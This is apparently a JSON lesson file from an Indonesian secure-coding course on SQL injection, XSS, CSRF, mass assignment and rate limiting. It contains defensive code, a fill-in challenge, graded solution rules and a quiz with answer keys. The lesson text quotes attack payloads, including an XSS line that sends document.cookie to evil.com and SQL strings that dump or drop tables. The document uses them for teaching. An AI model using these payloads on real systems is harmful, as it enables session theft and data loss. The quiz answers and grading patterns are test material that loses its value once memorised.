          "mistake": "Semua variabel berawalan VITE_ dibundel mentah ke JavaScript browser dan bisa dibaca siapa saja lewat View Source.",
          "industryFix": "Pertukaran code menggunakan client_secret wajib di backend, atau gunakan alur PKCE khusus klien publik."
        }
      ]
    },
    {
      "id": "f17-m8",
      "code": "17.8",
      "title": "Pertahanan OWASP I: SQL Injection ($1) & Cross-Site Scripting (XSS)",
      "summary": "Membedah secara mekanis bagaimana satu tanda kutip tunggal menghancurkan seluruh tabel database, mengapa Parameterized Query kebal 100%, dan cara menutup celah XSS di frontend.",
      "estimatedMinutes": 30,
      "includeSimulator": true,
      "paragraphs": [
        "SQL Injection (SQLi) adalah serangan paling legendaris namun masih sering muncul pada kode buru-buru. SQLi terjadi saat input pengguna digabungkan langsung ke dalam string perintah SQL lewat template literal (`SELECT * FROM products WHERE sku = '${sku}'`). Jika penyerang mengetik `' OR 1=1 --` pada kotak pencarian, query berubah menjadi `SELECT * FROM products WHERE sku = '' OR 1=1 --'`. Karena `1=1` selalu benar dan `--` mengomentari sisa query, seluruh isi tabel bocor—atau lebih parah lagi pada query berantai, penyerang bisa menjalankan `DROP TABLE orders;`!",
        "Solusi mutlak anti-SQL Injection BUKAN membersihkan tanda kutip dengan .replace(\"'\", \"\") (yang mudah diakali dengan encoding lain), melainkan 100% menggunakan Parameterized Query / Prepared Statement (`SELECT * FROM products WHERE sku = $1`, `[sku]`). Pada Parameterized Query, driver PostgreSQL mengirim struktur perintah SQL dan data parameter lewat dua saluran terpisah: mesin PostgreSQL memperlakukan `' OR 1=1 --` murni sebagai teks pencarian harfiah, TIDAK PERNAH dieksekusi sebagai kode SQL! (Catatan: nama kolom/tabel pada ORDER BY dinamis tidak bisa memakai `$1`; untuk itu wajib gunakan Allowlist tegas, misalnya `const SORT_MAP = { price: \"price\", name: \"name\" }`).",
        "Serangan kritis kedua adalah XSS (Cross-Site Scripting): penyerang menyisipkan kode JavaScript jahat (misal `<img src=x onerror=\"fetch('https://evil.com?c='+document.cookie)\">`) ke dalam input teks seperti nama produk atau catatan pelanggan. Jika aplikasi merendernya sebagai HTML mentah, skrip jahat itu akan tereksekusi di browser Owner ketika ia membuka laporan!",
        "Kabar baiknya: React secara bawaan melakukan Auto-Escaping pada semua teks di dalam `{product.name}` (mengubah `<` menjadi `&lt;`). Namun celah XSS langsung terbuka lebar begitu developer (atau AI) menggunakan `dangerouslySetInnerHTML`, `element.innerHTML = ...`, atau menerima URL `href={userUrl}` tanpa mengecek apakah diawali `javascript:alert(1)`! Selalu sanitasi jika terpaksa merender HTML kaya, validasi protokol URL (`https://`), dan pasang header Content-Security-Policy (CSP)."
      ],
      "dissectedCode": {
        "title": "Bedah Parameterized Query Anti-SQLi & Allowlist Pengurutan Dinamis",
        "language": "ts",
        "caption": "Menunjukkan cara aman mencari produk sekaligus menangani ORDER BY dinamis tanpa pernah menyambung string user ke SQL.",
        "lines": [
          {
            "code": "const ALLOWED_SORT_COLUMNS: Record<string, string> = {",
            "syntaxFocus": "Allowlist Kolom ORDER BY",
            "explanation": "Peta tertutup dari nilai query frontend ke nama kolom SQL sah di PostgreSQL.",
            "whyUsed": "Placeholder $1 tidak bisa dipakai untuk nama kolom/tabel; Allowlist adalah satu-satunya cara aman untuk sorting dinamis."
          },
          {
            "code": "  name: \"name ASC\", price_asc: \"price ASC\", price_desc: \"price DESC\", stock_asc: \"stock ASC\",",
            "syntaxFocus": "Nilai SQL statis & terkontrol",
            "explanation": "Setiap nilai di sisi kanan ditulis langsung oleh developer, bukan dari input pengguna.",
            "whyUsed": "Mustahil disusupi klausa jahat seperti \"; DROP TABLE products;--\"."
          },
          {
            "code": "};",
            "syntaxFocus": "Penutup Allowlist",
            "explanation": "Jika klien mengirim sort yang tidak ada di peta ini, otomatis jatuh ke nilai aman default.",
            "whyUsed": "Prinsip Allowlist (izinkan hanya yang diketahui aman) jauh lebih kuat daripada Blocklist."
          },
          {
            "code": "export async function searchProductsSafe(pool: Pool, queryText: string, sortKey: string, limit: number) {",
            "syntaxFocus": "Fungsi Repository Aman",
            "explanation": "Menerima parameter pencarian dari Controller dan menjalankannya secara terisolasi.",
            "whyUsed": "Semua query database melewati pola keamanan yang seragam."
          },
          {
            "code": "  const orderByClause = ALLOWED_SORT_COLUMNS[sortKey] ?? \"name ASC\";",
            "syntaxFocus": "Lookup Allowlist + Fallback Aman",
            "explanation": "Memastikan string yang masuk ke ORDER BY 100% berasal dari daftar statis kita sendiri.",
            "whyUsed": "Input sortKey = \"price; DELETE FROM orders\" akan diabaikan dan aman memakai \"name ASC\"."
          },
          {
            "code": "  const likePattern = `%${queryText.trim()}%`;",
            "syntaxFocus": "Pola ILIKE disiapkan sebagai nilai data",
            "explanation": "Menambahkan wildcard % di variabel JavaScript, lalu mengirimkannya sebagai parameter $1.",
            "whyUsed": "Tanda kutip tunggal di queryText tetap diperlakukan sebagai karakter pencarian biasa."
          },
          {
            "code": "  const sql = `SELECT id, sku, name, price, stock FROM products WHERE is_active = TRUE AND (name ILIKE $1 OR sku ILIKE $1) ORDER BY ${orderByClause} LIMIT $2`;",
            "syntaxFocus": "Parameterized Query ($1, $2)",
            "explanation": "Data pengguna ($1 dan $2) dipisahkan secara ketat dari kerangka perintah SQL.",
            "whyUsed": "PostgreSQL mengompilasi rencana query terlebih dahulu lalu mengisi $1/$2 murni sebagai nilai harfiah."
          },
          {
            "code": "  const result = await pool.query(sql, [likePattern, limit]);",
            "syntaxFocus": "Array argumen kedua pool.query",
            "explanation": "Mengirimkan nilai parameter secara terpisah lewat protokol biner driver pg.",
            "whyUsed": "Menutup 100% celah SQL Injection pada input pencarian dan pagination."
          },
          {
            "code": "  return result.rows;",
            "syntaxFocus": "Mengembalikan baris aman",
            "explanation": "Mengembalikan daftar produk bersih ke lapisan Service.",
            "whyUsed": "Hanya kolom publik yang dipilih (tidak pernah SELECT * sembarangan)."
          },
          {
            "code": "}",
            "syntaxFocus": "Penutup fungsi repository",
            "explanation": "Mengakhiri fungsi pencarian tahan SQL Injection.",
            "whyUsed": "Pola wajib untuk seluruh file di folder repositories/."
          }
        ]
      },
      "pitfalls": [
        {
          "title": "Menggunakan dangerouslySetInnerHTML atau innerHTML untuk menampilkan input user",
          "mistake": "Menonaktifkan perlindungan XSS bawaan React sehingga tag <script> atau onerror langsung dieksekusi di browser.",
          "industryFix": "Gunakan ekspresi JSX biasa {text}; jika benar-benar butuh HTML kaya, bersihkan dulu dengan DOMPurify."
        }
      ]
    },
    {
      "id": "f17-m9",
      "code": "17.9",
      "title": "Pertahanan OWASP II: CSRF, Mass Assignment, Rate Limiting & Security Headers",
      "summary": "Menutup 4 celah keamanan produksi yang sering dilupakan setelah Auth selesai: serangan tombol palsu lintas-situs, penyusupan field terlarang, brute-force login, dan header pertahanan HTTP.",
      "estimatedMinutes": 28,
      "paragraphs": [
        "CSRF (Cross-Site Request Forgery) mengeksploitasi fakta bahwa browser otomatis melampirkan Cookie ke domain asal. Bayangkan Owner TokoKarsa sedang login di tab 1, lalu di tab 2 ia membuka situs berita berisi form tersembunyi yang diam-diam mengirim POST ke https://api.tokokarsa.id/api/users/make-owner. Pertahanan berlapis anti-CSRF: (1) gunakan Cookie SameSite=Lax atau Strict, (2) wajibkan Content-Type: application/json untuk semua endpoint mutasi (HTML form biasa tidak bisa mengirim JSON lintas-origin tanpa preflight CORS!), dan (3) periksa header Origin/CSRF token pada aksi kritis.",
        "Mass Assignment terjadi ketika backend dengan malas melempar seluruh req.body langsung ke query INSERT/UPDATE (misalnya `await User.update(req.body)`). Penyerang yang mendaftar akun kasir cukup menyelipkan `\"role\": \"OWNER\"` atau `\"isActive\": true` ke dalam JSON pendaftaran, dan server yang polos langsung menjadikannya pemilik toko! Solusinya: SELALU lakukan Explicit Field Picking (Whitelisting)—hanya ambil field spesifik yang memang boleh diubah oleh endpoint tersebut (`const { name, email } = validatedBody`).",
        "Tanpa Rate Limiting, penyerang bisa menjalankan bot untuk menembak endpoint POST /api/auth/login sebanyak 10.000 kali per menit (Brute-Force / Credential Stuffing) hingga menemukan password kasir atau menjatuhkan CPU server! Pasang Rate Limiter ketat khusus pada endpoint autentikasi (misalnya maksimal 10 percobaan gagal per 15 menit per IP/akun) dan batas umum yang lebih longgar pada API kasir agar operasional normal tidak terganggu.",
        "Terakhir, pasang Security Headers standar (mudah lewat middleware helmet atau manual) di setiap respons server: X-Content-Type-Options: nosniff (mencegah browser menebak MIME type secara berbahaya), X-Frame-Options: DENY / frame-ancestors (anti Clickjacking), Strict-Transport-Security / HSTS (memaksa browser selalu memakai HTTPS), dan Content-Security-Policy (CSP) untuk membatasi asal skrip yang diizinkan berjalan."
      ],
      "dissectedCode": {
        "title": "Bedah Rate Limiter Anti Brute-Force, Security Headers & Anti Mass Assignment",
        "language": "ts",
        "caption": "Empat lapis pertahanan ringan namun berdampak besar pada ketangguhan server produksi.",
        "lines": [
          {
            "code": "const loginAttempts = new Map<string, { count: number; resetAt: number }>();",
            "syntaxFocus": "Pelacak jendela percobaan login",
            "explanation": "Menyimpan jumlah percobaan login per alamat IP dalam jendela waktu tertentu (di multi-server skala besar pakai Redis).",
            "whyUsed": "Membatasi bot brute-force sebelum sempat menguras CPU bcrypt dan database."
          },
          {
            "code": "export function loginRateLimiter(req: Request, res: Response, next: NextFunction) {",
            "syntaxFocus": "Middleware Rate Limiting",
            "explanation": "Dipasang tepat sebelum controller POST /api/auth/login.",
            "whyUsed": "Melindungi pintu autentikasi yang paling sering diserang bot internet."
          },
          {
            "code": "  const key = req.ip ?? \"unknown\"; const now = Date.now();",
            "syntaxFocus": "Identifikasi klien & waktu sekarang",
            "explanation": "Mengambil IP sumber request (pastikan app.set(\"trust proxy\", 1) jika di balik reverse proxy/Nginx).",
            "whyUsed": "Tanpa trust proxy di cloud, semua user akan terbaca memiliki IP proxy yang sama!"
          },
          {
            "code": "  const record = loginAttempts.get(key);",
            "syntaxFocus": "Ambil catatan jendela aktif",
            "explanation": "Memeriksa apakah IP ini sudah pernah mencoba login dalam 15 menit terakhir.",
            "whyUsed": "Menentukan apakah batas 10 percobaan sudah terlampaui."
          },
          {
            "code": "  if (record && now < record.resetAt && record.count >= 10) {",
            "syntaxFocus": "Ambang batas 10 percobaan / 15 menit",
            "explanation": "Menolak percobaan ke-11 hingga waktu jendela habis.",
            "whyUsed": "Membuat serangan brute-force menjadi tidak realistis secara waktu."
          },
          {
            "code": "    return res.status(429).json({ error: { code: \"TOO_MANY_REQUESTS\", message: \"Terlalu banyak percobaan login. Coba lagi 15 menit.\" } });",
            "syntaxFocus": "HTTP 429 Too Many Requests",
            "explanation": "Kode status standar RFC untuk penolakan akibat melampaui batas frekuensi permintaan.",
            "whyUsed": "Memberi sinyal jelas bagi klien dan sistem monitoring bahwa pembatasan aktif."
          },
          {
            "code": "  }",
            "syntaxFocus": "Akhir cek limit",
            "explanation": "Jika masih di bawah batas atau jendela sudah kedaluwarsa, perbarui penghitung.",
            "whyUsed": "Pengguna sah yang salah ketik password 2–3 kali tetap bisa masuk normal."
          },
          {
            "code": "  const nextCount = record && now < record.resetAt ? record.count + 1 : 1;",
            "syntaxFocus": "Reset otomatis setelah jendela berakhir",
            "explanation": "Menaikkan hitungan dalam jendela aktif atau memulai hitungan baru dari 1.",
            "whyUsed": "Mencegah IP pengguna terblokir permanen."
          },
          {
            "code": "  loginAttempts.set(key, { count: nextCount, resetAt: record && now < record.resetAt ? record.resetAt : now + 15 * 60 * 1000 });",
            "syntaxFocus": "Simpan jendela 15 menit",
            "explanation": "Memperbarui status pelacak sebelum meneruskan request ke handler login.",
            "whyUsed": "Sederhana, cepat (O(1)), dan langsung melindungi server."
          },
          {
            "code": "  return next();",
            "syntaxFocus": "Lanjutkan ke controller login",
            "explanation": "Menyerahkan request ke proses verifikasi kredensial.",
            "whyUsed": "Alur normal berjalan mulus bagi pengguna sah."
          },
          {
            "code": "}",
            "syntaxFocus": "Penutup Rate Limiter",
            "explanation": "Mengakhiri middleware anti brute-force.",
            "whyUsed": "Sekarang perhatikan pola Anti Mass Assignment & Security Headers di bawahnya."
          },
          {
            "code": "export function securityHeaders(_req: Request, res: Response, next: NextFunction) {",
            "syntaxFocus": "Middleware Security Headers",
            "explanation": "Menyisipkan header pertahanan HTTP standar di setiap respons keluar.",
            "whyUsed": "Mengaktifkan fitur keamanan bawaan browser pengguna secara otomatis."
          },
          {
            "code": "  res.setHeader(\"X-Content-Type-Options\", \"nosniff\");",
            "syntaxFocus": "Anti MIME-Sniffing",
            "explanation": "Memaksa browser mematuhi Content-Type server dan tidak mencoba mengeksekusi file teks sebagai script.",
            "whyUsed": "Mencegah celah eksekusi skrip dari file unggahan."
          },
          {
            "code": "  res.setHeader(\"Referrer-Policy\", \"strict-origin-when-cross-origin\");",
            "syntaxFocus": "Perlindungan privasi Referrer",
            "explanation": "Mencegah path URL sensitif bocor saat pengguna mengklik tautan keluar.",
            "whyUsed": "Best practice standar OWASP Secure Headers."
          },
          {
            "code": "  return next();",
            "syntaxFocus": "Lanjutkan pipa Express",
            "explanation": "Meneruskan request setelah header pertahanan terpasang.",
            "whyUsed": "Dipasang paling awal di server.ts sebelum seluruh rute."
          },
          {
            "code": "}",
            "syntaxFocus": "Penutup securityHeaders",
            "explanation": "Header pertahanan aktif untuk seluruh endpoint.",
            "whyUsed": "Dapat juga dilengkapi dengan library helmet untuk cakupan penuh termasuk CSP & HSTS."
          }
        ]
      },
      "pitfalls": [
        {
          "title": "Menulis User.create(req.body) langsung tanpa field picking",
          "mistake": "Pengguna bebas menyisipkan field \"role\": \"OWNER\" atau \"balance\": 99999999 di payload JSON registrasi.",
          "industryFix": "Selalu petik field secara eksplisit dan tetapkan nilai sensitif seperti role = \"CASHIER\" secara hardcoded di server."
        }
      ]
    }
  ],
  "challenge": {
    "title": "Tutup 5 Celah Keamanan Kritis (SQLi, RBAC, Cookie & Password) di TokoKarsa",
    "fileName": "authSecurity.ts",
    "language": "ts",
    "context": "Audit keamanan menemukan 5 lubang besar pada kode autentikasi dan pencarian TokoKarsa: masih memakai template string SQL, status otorisasi salah, belum memasang HttpOnly Cookie, dan belum memverifikasi hash bcrypt. Lengkapi 5 bagian kosong di bawah ini.",
    "lines": [
      {
        "lineNumber": 1,
        "parts": [
          {
            "type": "text",
            "value": "const isValid = await bcrypt."
          },
          {
            "type": "blank",
            "blankId": "b1"
          },
          {
            "type": "text",
            "value": "(plainPassword, user.passwordHash);"
          }
        ]
      },
      {
        "lineNumber": 2,
        "parts": [
          {
            "type": "text",
            "value": "res.cookie(\"tk_session\", token, { "
          },
          {
            "type": "blank",
            "blankId": "b2"
          },
          {
            "type": "text",
            "value": ": true, secure: true, sameSite: \"lax\" });"
          }
        ]
      },
      {
        "lineNumber": 3,
        "parts": [
          {
            "type": "text",
            "value": "if (req.user.role !== \"OWNER\") return res.status("
          },
          {
            "type": "blank",
            "blankId": "b3"
          },
          {
            "type": "text",
            "value": ").json({ error: { code: \"FORBIDDEN\" } });"
          }
        ]
      },
      {
        "lineNumber": 4,
        "parts": [
          {
            "type": "text",
            "value": "const resDb = await pool.query(\"SELECT id, sku, name FROM products WHERE sku = "
          },
          {
            "type": "blank",
            "blankId": "b4"
          },
          {
            "type": "text",
            "value": "\", [sku]);"
          }
        ]
      },
      {
        "lineNumber": 5,
        "parts": [
          {
            "type": "text",
            "value": "if (attempts >= 10) return res.status("
          },
          {
            "type": "blank",
            "blankId": "b5"
          },
          {
            "type": "text",
            "value": ").json({ error: { code: \"TOO_MANY_REQUESTS\" } });"
          }
        ]
      }
    ],
    "blanks": {
      "b1": {
        "id": "b1",
        "placeholder": "metode cek",
        "acceptedAnswers": [
          "compare"
        ],
        "hint": "Metode bcrypt untuk mencocokkan password input dengan hash tersimpan secara aman.",
        "widthCh": 10
      },
      "b2": {
        "id": "b2",
        "placeholder": "flag cookie",
        "acceptedAnswers": [
          "httponly",
          "httpOnly"
        ],
        "hint": "Bendera Cookie yang melarang JavaScript document.cookie membaca token sesi (anti-XSS).",
        "widthCh": 11
      },
      "b3": {
        "id": "b3",
        "placeholder": "kode",
        "acceptedAnswers": [
          "403"
        ],
        "hint": "Kode status HTTP saat user sudah login tetapi tidak punya hak akses peran (Forbidden).",
        "widthCh": 6
      },
      "b4": {
        "id": "b4",
        "placeholder": "param SQL",
        "acceptedAnswers": [
          "$1"
        ],
        "hint": "Placeholder Parameterized Query pertama di PostgreSQL (driver pg).",
        "widthCh": 6
      },
      "b5": {
        "id": "b5",
        "placeholder": "kode",
        "acceptedAnswers": [
          "429"
        ],
        "hint": "Kode status HTTP standar saat batas Rate Limiter terlampaui (Too Many Requests).",
        "widthCh": 6
      }
    },
    "expectedOutput": [
      "[OK] Verifikasi kredensial memakai bcrypt.compare secara aman.",
      "[OK] Sesi dilindungi bendera HttpOnly + Secure + SameSite.",
      "[OK] Otorisasi RBAC menolak 403, Rate Limit menolak 429, dan SQL bebas injeksi via $1."
    ]
  },
  "scratchMission": {
    "title": "Bangun Modul Keamanan Lengkap TokoKarsa (RBAC, Anti-IDOR, Cookie & Parameterized Query)",
    "milestoneName": "Milestone 06 · Benteng Autentikasi & OWASP",
    "scenario": "Tulis modul server/middleware/security.ts yang mengimplementasikan: (1) middleware requireRole(...roles) yang menolak 401/403, (2) helper penerbitan Cookie sesi dengan HttpOnly/Secure/SameSite, (3) fungsi cek kepemilikan Anti-IDOR untuk struk kasir, dan (4) fungsi pencarian produk PostgreSQL yang kebal SQL Injection menggunakan placeholder $1.",
    "fileName": "server/middleware/security.ts",
    "requirements": [
      "Buat middleware requireRole(...allowedRoles) yang membalas 401 jika belum login dan 403 jika peran tidak sesuai.",
      "Buat fungsi setSessionCookie yang memasang httpOnly: true, secure, dan sameSite.",
      "Buat penjaga Anti-IDOR yang memverifikasi order.cashierId === req.user.id (kecuali OWNER).",
      "Buat fungsi query produk PostgreSQL memakai Parameterized Query ($1) tanpa interpolasi string input user."
    ],
    "guidedSteps": [
      {
        "stepNumber": 1,
        "title": "Buat Middleware RBAC requireRole (401 & 403)",
        "instruction": "Tulis fungsi requireRole(...allowedRoles) yang mengembalikan middleware Express: balas 401 jika !req.user, balas 403 jika !allowedRoles.includes(req.user.role), selain itu panggil next().",
        "whyItMatters": "Menegakkan batas izin di server agar kasir tidak bisa menembak endpoint milik Owner lewat Postman.",
        "syntaxTip": "export function requireRole(...allowedRoles: UserRole[]) {\n  return (req, res, next) => {\n    if (!req.user) return res.status(401).json({ error: { code: \"UNAUTHENTICATED\" } });\n    if (!allowedRoles.includes(req.user.role)) return res.status(403).json({ error: { code: \"FORBIDDEN\" } });\n    return next();\n  };\n}",
        "ruleIds": [
          "r1",
          "r2"
        ]
      },
      {
        "stepNumber": 2,
        "title": "Buat Helper Cookie Sesi dengan 3 Perisai Keamanan",
        "instruction": "Tulis fungsi setSessionCookie(res, token) yang memanggil res.cookie(\"tk_session\", token, { httpOnly: true, secure: true, sameSite: \"lax\" }).",
        "whyItMatters": "Menutup celah pencurian sesi oleh XSS (HttpOnly), penyadapan jaringan (Secure), dan serangan CSRF dasar (SameSite).",
        "syntaxTip": "res.cookie(\"tk_session\", token, { httpOnly: true, secure: true, sameSite: \"lax\", path: \"/api\" });",
        "ruleIds": [
          "r3"
        ]
      },
      {
        "stepNumber": 3,
        "title": "Tulis Penjaga Anti-IDOR Berbasis Identitas Server",
        "instruction": "Buat fungsi assertCanViewOrder(user, orderCashierId) yang mengizinkan OWNER atau jika user.id === orderCashierId, dan melempar error/false jika tidak cocok.",
        "whyItMatters": "Mencegah Kasir A mengintip struk milik Kasir B dengan mengubah angka ID di URL.",
        "syntaxTip": "export function canViewOrder(user: AuthUser, orderCashierId: number): boolean {\n  return user.role === \"OWNER\" || user.id === orderCashierId;\n}",
        "ruleIds": [
          "r4"
        ]
      },
      {
        "stepNumber": 4,
        "title": "Tulis Query Pencarian PostgreSQL Kebal SQL Injection ($1)",
        "instruction": "Buat fungsi findProductBySku(pool, sku) yang memanggil pool.query(\"SELECT id, sku, name, price, stock FROM products WHERE sku = $1\", [sku]).",
        "whyItMatters": "Memisahkan struktur perintah SQL dari data masukan user secara fisik di driver PostgreSQL.",
        "syntaxTip": "export async function findProductBySku(pool: DbPool, sku: string) {\n  return pool.query(\"SELECT id, sku, name, price, stock FROM products WHERE sku = $1\", [sku]);\n}",
        "ruleIds": [
          "r5"
        ]
      }
    ],
    "starterCode": "import { NextFunction, Request, Response } from 'express';\n\nexport type UserRole = 'CASHIER' | 'INVENTORY' | 'OWNER';\n\nexport interface AuthUser {\n  id: number;\n  role: UserRole;\n}\n\n// Langkah 1: Middleware RBAC requireRole (401 & 403)\n\n// Langkah 2: Helper setSessionCookie (httpOnly, secure, sameSite)\n\n// Langkah 3: Fungsi Anti-IDOR canViewOrder\n\n// Langkah 4: Query PostgreSQL aman anti SQL Injection ($1)\n",
    "solutionCode": "import { NextFunction, Request, Response } from 'express';\n\nexport type UserRole = 'CASHIER' | 'INVENTORY' | 'OWNER';\n\nexport interface AuthUser {\n  id: number;\n  role: UserRole;\n}\n\ninterface AuthedRequest extends Request {\n  user?: AuthUser;\n}\n\ninterface DbPool {\n  query: (sql: string, params: unknown[]) => Promise<{ rows: unknown[] }>;\n}\n\nexport function requireRole(...allowedRoles: UserRole[]) {\n  return (req: AuthedRequest, res: Response, next: NextFunction) => {\n    if (!req.user) {\n      return res.status(401).json({ error: { code: 'UNAUTHENTICATED', message: 'Silakan login.' } });\n    }\n    if (!allowedRoles.includes(req.user.role)) {\n      return res.status(403).json({ error: { code: 'FORBIDDEN', message: 'Izin akses ditolak.' } });\n    }\n    return next();\n  };\n}\n\nexport function setSessionCookie(res: Response, token: string) {\n  res.cookie('tk_session', token, {\n    httpOnly: true,\n    secure: process.env.NODE_ENV === 'production',\n    sameSite: 'lax',\n    maxAge: 8 * 60 * 60 * 1000,\n    path: '/api',\n  });\n}\n\nexport function canViewOrder(user: AuthUser, orderCashierId: number): boolean {\n  return user.role === 'OWNER' || user.id === orderCashierId;\n}\n\nexport async function findProductBySku(pool: DbPool, sku: string) {\n  const result = await pool.query(\n    'SELECT id, sku, name, price, stock FROM products WHERE sku = $1 AND is_active = TRUE',\n    [sku.trim().toUpperCase()]\n  );\n  return result.rows[0] ?? null;\n}\n",
    "rules": [
      {
        "id": "r1",
        "label": "Middleware requireRole menolak user yang belum login dengan 401",
        "anyPatterns": [
          "status(401)"
        ]
      },
      {
        "id": "r2",
        "label": "Middleware requireRole menolak peran yang tidak berhak dengan 403",
        "anyPatterns": [
          "status(403)"
        ]
      },
      {
        "id": "r3",
        "label": "Konfigurasi Cookie sesi aman (httpOnly, secure, sameSite)",
        "anyPatterns": [
          "httponly",
          "samesite"
        ]
      },
      {
        "id": "r4",
        "label": "Pemeriksaan kepemilikan Anti-IDOR (OWNER atau pemilik data)",
        "anyPatterns": [
          "owner",
          "cashierid"
        ]
      },
      {
        "id": "r5",
        "label": "Query PostgreSQL menggunakan Parameterized Query ($1) anti-SQLi",
        "anyPatterns": [
          "$1",
          "pool.query"
        ]
      }
    ],
    "expectedOutput": [
      "[PASS] Gerbang RBAC 401/403 aktif melindungi endpoint berdasarkan peran.",
      "[PASS] Cookie sesi dikonfigurasi dengan HttpOnly, Secure, dan SameSite.",
      "[PASS] Penjaga Anti-IDOR dan Parameterized Query ($1) menutup celah OWASP utama."
    ]
  },
  "quiz": [
    {
      "id": "f17-q1",
      "question": "Kasir sudah berhasil login dengan password benar, lalu mencoba mengakses laporan laba bersih khusus Owner. Kode status HTTP apa yang wajib dikembalikan server?",
      "options": [
        "400 Bad Request",
        "401 Unauthorized",
        "403 Forbidden",
        "404 Not Found"
      ],
      "correctIndex": 2,
      "explanation": "401 untuk gagal autentikasi (belum login/token tidak sah), sedangkan 403 Forbidden untuk gagal otorisasi (sudah login tetapi tidak punya izin peran)."
    },
    {
      "id": "f17-q2",
      "question": "Mengapa SHA-256 tidak disarankan untuk meng-hash password pengguna di tabel users?",
      "options": [
        "Karena SHA-256 bisa didekripsi balik dengan mudah",
        "Karena SHA-256 dirancang terlalu cepat dihitung oleh GPU sehingga sangat rentan terhadap serangan brute-force bila database bocor",
        "Karena SHA-256 hanya bisa memproses password maksimal 8 karakter",
        "Karena Node.js tidak mendukung algoritma SHA-256"
      ],
      "correctIndex": 1,
      "explanation": "Password manusia harus di-hash dengan algoritma lambat adaptif + salt otomatis seperti Argon2id atau bcrypt."
    },
    {
      "id": "f17-q3",
      "question": "Mengapa menyimpan JWT/session token di HttpOnly Cookie lebih aman daripada localStorage?",
      "options": [
        "Karena Cookie kapasitasnya 50 MB sedangkan localStorage hanya 1 KB",
        "Karena bendera HttpOnly membuat token sama sekali tidak bisa dibaca oleh JavaScript jika terjadi serangan XSS",
        "Karena Cookie otomatis meng-enkripsi isi database PostgreSQL",
        "Karena localStorage tidak bisa dipakai di Google Chrome"
      ],
      "correctIndex": 1,
      "explanation": "Skrip XSS dapat membaca localStorage dalam satu baris kode, sedangkan HttpOnly Cookie terlindungi di level browser."
    },
    {
      "id": "f17-q4",
      "question": "Apa kesalahan keamanan terbesar jika Anda menaruh `if (user.role === \"OWNER\")` HANYA pada komponen tombol di React?",
      "options": [
        "Membuat tampilan tombol menjadi miring di layar ponsel",
        "Pengguna dengan peran CASHIER tetap bisa menembak endpoint API backend secara langsung menggunakan Postman/curl",
        "Membuat React me-render halaman dua kali",
        "Tidak ada kesalahan, pemeriksaan di React sudah 100% cukup"
      ],
      "correctIndex": 1,
      "explanation": "Pemeriksaan di frontend hanya untuk UX; pemeriksaan RBAC yang sesungguhnya wajib ditegakkan oleh middleware di server."
    },
    {
      "id": "f17-q5",
      "question": "Kasir A mengganti URL dari GET /api/orders/101 menjadi GET /api/orders/102 (milik Kasir B) dan berhasil melihat datanya. Jenis kerentanan apakah ini?",
      "options": [
        "SQL Injection",
        "IDOR (Insecure Direct Object Reference / Broken Object Level Authorization)",
        "Memory Leak",
        "DNS Spoofing"
      ],
      "correctIndex": 1,
      "explanation": "IDOR terjadi ketika endpoint tidak memverifikasi apakah pengguna yang sedang login benar-benar pemilik (atau berhak atas) objek ID tersebut."
    },
    {
      "id": "f17-q6",
      "question": "Mengapa Parameterized Query (`SELECT * FROM products WHERE sku = $1`, `[sku]`) kebal 100% terhadap SQL Injection?",
      "options": [
        "Karena otomatis menghapus semua tanda spasi dari input pengguna",
        "Karena struktur perintah SQL dan nilai data dikirim terpisah sehingga input pengguna tidak pernah dieksekusi sebagai kode SQL",
        "Karena otomatis mematikan database jika ada tanda kutip tunggal",
        "Karena mengenkripsi nama tabel menjadi angka acak"
      ],
      "correctIndex": 1,
      "explanation": "Driver PostgreSQL memisahkan kerangka query dari parameter data sehingga payload seperti `' OR 1=1 --` hanya dianggap teks pencarian biasa."
    },
    {
      "id": "f17-q7",
      "question": "Bagaimana cara mencegah serangan Mass Assignment pada endpoint pendaftaran atau pembaruan profil?",
      "options": [
        "Melempar seluruh req.body langsung ke query UPDATE agar kode lebih singkat",
        "Melakukan Explicit Field Picking (Whitelisting) hanya pada kolom yang diizinkan dan menetapkan field sensitif (role) di server",
        "Mengubah method HTTP menjadi GET",
        "Mematikan header Content-Type: application/json"
      ],
      "correctIndex": 1,
      "explanation": "Whitelisting field mencegah penyerang menyelipkan kolom terlarang seperti role: \"OWNER\" ke payload JSON."
    },
    {
      "id": "f17-q8",
      "question": "Mengapa endpoint POST /api/auth/login wajib dipasangi Rate Limiter (HTTP 429) dengan batas ketat?",
      "options": [
        "Agar pengguna tidak bisa login lebih dari sekali seumur hidup",
        "Untuk menahan serangan brute-force / credential stuffing otomatis dan mencegah CPU bcrypt terkuras habis",
        "Untuk menggantikan kebutuhan password hashing",
        "Agar browser menyimpan password secara otomatis"
      ],
      "correctIndex": 1,
      "explanation": "Rate limiting membatasi frekuensi percobaan login gagal per IP/akun sehingga serangan penebakan kata sandi otomatis langsung terblokir."
    }
  ]
};
